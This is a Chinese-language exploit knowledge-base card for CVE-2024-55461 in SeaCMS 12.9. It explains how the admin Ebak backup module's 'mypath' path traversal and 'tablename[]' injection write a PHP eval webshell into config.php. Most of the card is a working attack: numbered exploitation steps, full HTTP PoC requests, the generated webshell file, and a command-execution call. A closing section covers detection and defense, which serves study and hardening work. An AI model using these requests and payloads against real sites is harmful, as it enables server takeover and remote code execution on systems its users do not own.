---
id: web-php-rce-seacms-ebak-backup-mypath-traversal-tablename-config-injection
title: SeaCMS 12.9 后台内置 Ebak 备份 mypath 路径穿越 + tablename 注入 config.php getshell（CVE-2024-55461）
type: scenario
domain: web
path: web/php/rce
technique: seacms-ebak-backup-mypath-traversal-tablename-config-injection
tags:
- php
- rce
- seacms
- empirebak
- backup
- path-traversal
- code-injection
- webshell
- cms
- cve-2024-55461
cve:
- CVE-2024-55461
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1080
  verified_at: '2026-12-12T15:26:18+08:00'
  notes: 已对照原文13张图核对；mypath=../aaa与调试截图一致；getshell已实证；原文未明确受影响版本区间，未填版本
url: /docs/web/php/rce/web-php-rce-seacms-ebak-backup-mypath-traversal-tablename-config-injection/
draft: false
kb_aliases:
- CVE-2024-55461
- SeaCMS ebak 备份 getshell
- 海洋CMS config.php 注入
- phomebak DoEbak mypath 穿越
- Ebak tablename 注入写马
---

## 一句话结论

SeaCMS 12.9 后台（入口目录随机）内置的 Ebak/帝国备份王模块 `ebak/phomebak.php` 在 `phome=DoEbak` 时把 POST 参数拼成 PHP 配置写入 `bdata/<mypath>/config.php`：`mypath` 未过滤可 `../` 穿越控制写入目录，`tablename[]` 未过滤可闭合 `$b_table="..."` 的双引号串插入 `eval`，一次备份请求即可把可执行的 PHP 一句话马写到 Web 可访问目录（CVE-2024-55461）。

## 原理

- **入口**：SeaCMS 的后台目录名随机，但 Ebak 备份模块随后台整体部署在 `/<后台目录>/ebak/`。`phomebak.php` 判断 `phome=="DoEbak"` 时调用 `Ebak_DoEbak($_POST)`，所有备份参数均直接来自 POST。
- **路径穿越（控制写到哪里）**：`Ebak_DoEbak($add)` 中只有 `mypath` 为空时才生成默认目录名（`数据库名_日期`）；非空时直接把 `$add['mypath']` 拼到 `$bakpath` 后面：目录创建 `DoMkdir($bakpath."/".$add['mypath'])`、说明文件 `$bakpath."/".$add['mypath']."/readme.txt"`、配置文件 `$cfile=$bakpath."/".$add['mypath']."/config.php"`，全程没有 `../` 过滤或 realpath 校验。本例 `$bakpath="bdata"`，`mypath=../aaa` 时 config.php 落在 `ebak/aaa/config.php`，即 Web 可直接访问的目录；更深层级的 `../../../../..` 可把文件写到 Web 根甚至任意可写路径。
- **代码注入（控制写什么）**：代码循环 `$b_table.=$tablename[$i].","` 把每个表名原样拼接，随后写进模板 `$string="<?php \$b_table=\"".$b_table."\";..."`；`tablename` 未做 addslashes 或引号转义。提交 `tablename[]=";eval($_POST['a']);/*` 后生成：
  ```php
  $b_table="";eval($_POST['a']);/*,";
  ```
  双引号先闭合字符串字面量，`eval($_POST['a'])` 成为独立语句，`/*` 把模板剩余内容整体注释（文件中没有 `*/`，注释直到 EOF），文件仍是合法 PHP。
- **同一模板的第二个注入点**：`$d_table` 也把 tablename 拼成 `$tb[<表名>]=0;`（本例调试值为 `$tb[";eval($_POST['a']);/*]=0;\r\n`），只是本 payload 下该行已被上方的 `/*` 注释；换用 `@eval($_POST[x])` 之类可单独作为数组下标表达式注入。
- **写入实现**：`WriteFiletext_n($filepath,$string)` 为 `fopen($filepath,"w")` + `fputs`，写入后 `chmod($filepath,0777)`，不校验扩展名与内容；`config.php` 文件名固定，天然可被 PHP 解析。
- **为什么成立**：初始化备份本来就要重写 config.php，属于正常业务功能；攻击者不需要上传点或文件包含，只要控制"目录名字符串"和"表名数组"两个参数，就借合法配置生成流程落地任意 PHP 代码。

## 触发条件

- 攻击者持有 SeaCMS 后台管理员会话（后台目录名随机，但登录后即可访问 `/<后台目录>/ebak/ChangeTable.php` 与 `phomebak.php`）。
- `bdata/` 及 mypath 指向的目标目录对 Web 进程可写（备份功能可正常使用即默认满足）。
- config.php 落地目录可被 HTTP 访问且未禁止 PHP 执行（后台目录通常在 Web 根内，默认满足）。

## 利用步骤

1. 登录后台，进入备份页 `/<后台目录>/ebak/ChangeTable.php`，选一张表点击"开始备份"并抓包（也可直接向 `phomebak.php` 提交初始化参数）。
2. 把 `mypath` 改为相对穿越路径（本例 `../aaa`，按目标 `bdata` 与期望落地目录的相对深度调整），把 `tablename[]` 改为 `";eval($_POST['a']);/*`，其余字段保持正常备份参数，提交。
3. 响应提示"初始化备份成功，正在进入备份表备份"，`DoMkdir` 自动创建目标目录；目标目录下生成 `readme.txt` 与 `config.php`，后者首行为 `$b_table="";eval($_POST['a']);/*";`。
4. 直接 POST 访问该 config.php，参数 `a` 传入任意 PHP 代码（如 `a=system('whoami');`），eval 执行并回显，即得到一句话木马。
5. 清理：删除穿越目录下的 config.php 与 readme.txt，恢复备份路径配置，排查后台会话与访问日志。

## PoC

```http
POST /<后台随机目录>/ebak/phomebak.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

phome=DoEbak&mydbname=seacms&baktype=0&filesize=1024&bakline=1000&autoauf=1&bakstru=1&dbchar=utf8&bakdatatype=1&mypath=../aaa&insertf=replace&waitbaktime=0&readme=&tablename%5B%5D=%22%3Beval(%24_POST%5B%27a%27%5D)%3B%2F*&Submit=%E5%BC%80%E5%A7%8B%E5%A4%87%E4%BB%BD
```

生成的 `ebak/aaa/config.php`（节选）：

```php
<?php
$b_table="";eval($_POST['a']);/*";
$tb[";eval($_POST['a']);/*"]=0;
...
```

```http
POST /<后台随机目录>/ebak/aaa/config.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

a=system('whoami');
```

说明：payload、参数与生成文件内容取自本例抓包与调试输出；未在本机复跑。

## 变体与关联

- [[web-php-rce-empirebak-backup-tablename-config-injection]]：同一 `Ebak_DoEbak` sink 的独立 EmpireBak v5.1 形态，payload 走 `$tb[...]` 数组下标注入 `1]=1;eval($_POST[0]);//`，默认写 `bdata/config.php`；本卡是 SeaCMS 内置 Ebak + `$b_table` 双引号闭合 + mypath 穿越到指定目录。
- [[web-php-rce-empirecms-source-leak-enewsuser-ebak-getshell]]：EmpireCMS 内置 Ebak 的实战链，payload 为 `tablename[]=@eval($_POST[123])` 直接作为 `$tb[...]` 下标表达式；本卡是同一生成模板的第三种注入位置（闭合 `$b_table` 字符串）。
- 变体：`mypath` 可控制任意深度与目录名，也可覆盖既有文件；`tablename` 还可注入 `$d_table` 的 `$tb[...]` 位置；目标文件名固定为 config.php，可结合目录穿越把马放到 Web 根。
- 边界：需要后台权限；目标目录不可写或 config.php 所在目录禁止 PHP 执行时失效；`/*` 依赖文件后续无 `*/`，更换 payload 时需保证生成文件语法合法。

## 检测与防御

- 检测：`phomebak.php` 请求中 `mypath` 含 `../`，`tablename[]` 含双引号、分号、`eval(`、`$_POST` 等代码特征。
- 检测：备份目录（`bdata/`）之外的 Web 目录出现 `config.php` + `readme.txt` 组合文件；对备份 config.php 的直接 POST 访问。
- 防御：升级 SeaCMS 或移除后台不用的 Ebak 备份模块；`mypath` 只允许白名单字符并固定到备份根目录（realpath 前缀校验）；`tablename` 与 `SHOW TABLES` 白名单比对，配置用 `var_export`/`json_encode` 生成而非字符串拼接；备份目录禁止脚本执行与 HTTP 访问；后台限制来源 IP 并使用强口令。
